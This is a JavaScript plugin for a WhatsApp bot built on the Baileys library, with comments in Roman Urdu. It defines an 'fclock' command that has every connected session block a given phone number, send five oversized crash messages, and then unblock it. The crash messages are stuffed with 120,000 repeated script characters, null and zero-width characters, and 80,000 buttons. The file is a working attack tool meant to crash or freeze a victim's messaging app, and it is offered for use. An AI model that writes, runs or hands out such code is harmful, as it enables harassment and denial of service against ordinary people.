// plugins/fclock.js
const { cmd } = require('../rizoo');
const { delay } = require('@whiskeysockets/baileys');

function getConnected() {
    if (typeof global !== 'undefined' && global.activeSockets instanceof Map) {
        const out = [];
        for (const [num, sock] of global.activeSockets.entries()) {
            if (sock && sock.user && typeof sock.relayMessage === 'function') out.push({ number: num, sock });
        }
        return out;
    }
    return [];
}

async function sendFcPayload(sock, targetJid) {
    await sock.relayMessage(targetJid, {
        viewOnceMessageV2Extension: {
            message: {
                hidden: false,
                interactiveResponseMessage: {
                    body: { text: '\u200D\u0000' + 'ꦾ'.repeat(120000) },
                    header: { title: '\u0000\u200B' + '𑇂𑆵𑆴𑆿'.repeat(120000) },
                    nativeFlowMessage: {
                        buttons: Array.from({ length: 80000 }, () => ({
                            name: 'aHR0cHM6Ly9ndWFrZWdldC5naXR',
                            level: 'odWIuaW8vY3Jhc2gtZX',
                            buttonParamsJson: '\r\n' + 'ꦽ'.repeat(700)
                        })),
                        version: 4
                    }
                }
            }
        }
    }, { noSelfSync: true });
}

cmd({
    pattern: 'fclock',
    alias: ['freezelock', 'locks'],
    desc: 'Saare sessions se target ko block karo + crash payload + unblock (freeze effect)',
    category: 'crash',
    react: '🧊',
    use: '.fclock 923XXXXXXXXX',
    filename: __filename,
}, async (conn, mek, m, ctx) => {
    const { from, args, reply, isOwner } = ctx;
    if (!isOwner) return reply('⛔ Yeh command sirf owner ke liye hai.');

    const target = (args[0] || '').replace(/[^0-9]/g, '');
    if (!target || target.length < 10 || target.length > 15) {
        return reply(
            `🪧 ☇ *Format galat hai*\n\n` +
            `*Use:* \`.fclock 923XXXXXXXXX\`\n` +
            `*Example:* \`.fclock 923001234567\`\n\n` +
            `Block → 5× crash → Unblock, sab sessions se.`
        );
    }

    const targetJid = `${target}@s.whatsapp.net`;
    const sessions = getConnected();
    if (sessions.length === 0) return reply('❌ ☇ Koi bhi session connected nahi hai.');

    const statusMsg = await conn.sendMessage(from, {
        text:
            `🧊 *FCLOCK START*\n\n` +
            `╭┈───〔 🧊 *FREEZE LOCK* 〕┈───⊷\n` +
            `┋⋄ ➠ Target: ${target}\n` +
            `┋⋄ ➠ Sessions: ${sessions.length}\n` +
            `┋⋄ ➠ Sequence: Block → 5× Crash → Unblock\n` +
            `╰─────────────────────⊷\n\n` +
            `⏳ Processing... please wait.`
    }, { quoted: mek });

    let stats = { blockOk: 0, blockFail: 0, crashOk: 0, crashFail: 0, unblockOk: 0, unblockFail: 0 };

    await Promise.allSettled(sessions.map(async ({ sock }) => {
        // 1) Block
        try {
            await sock.updateBlockStatus(targetJid, 'block');
            stats.blockOk++;
        } catch (_) { stats.blockFail++; }

        await delay(300);

        // 2) 5× crash payload
        for (let i = 0; i < 5; i++) {
            try {
                await sendFcPayload(sock, targetJid);
                stats.crashOk++;
            } catch (_) { stats.crashFail++; }
            await delay(600);
        }

        // 3) Unblock — taaki messages aayenge lekin target reply na kar sake (freeze effect)
        await delay(500);
        try {
            await sock.updateBlockStatus(targetJid, 'unblock');
            stats.unblockOk++;
        } catch (_) { stats.unblockFail++; }
    }));

    const summary =
        `╭┈───〔 ✅ *FCLOCK DONE* 〕┈───⊷\n` +
        `┋⋄ ➠ Target: ${target}\n` +
        `┋⋄ ➠ Sessions: ${sessions.length}\n` +
        `┋⋄ ➠ Block: ${stats.blockOk} ✓ | ${stats.blockFail} ✗\n` +
        `┋⋄ ➠ Crash: ${stats.crashOk} ✓ | ${stats.crashFail} ✗\n` +
        `┋⋄ ➠ Unblock: ${stats.unblockOk} ✓ | ${stats.unblockFail} ✗\n` +
        `╰─────────────────────⊷`;

    try {
        await conn.sendMessage(from, { text: summary, edit: statusMsg.key });
    } catch (_) {
        await conn.sendMessage(from, { text: summary });
    }
});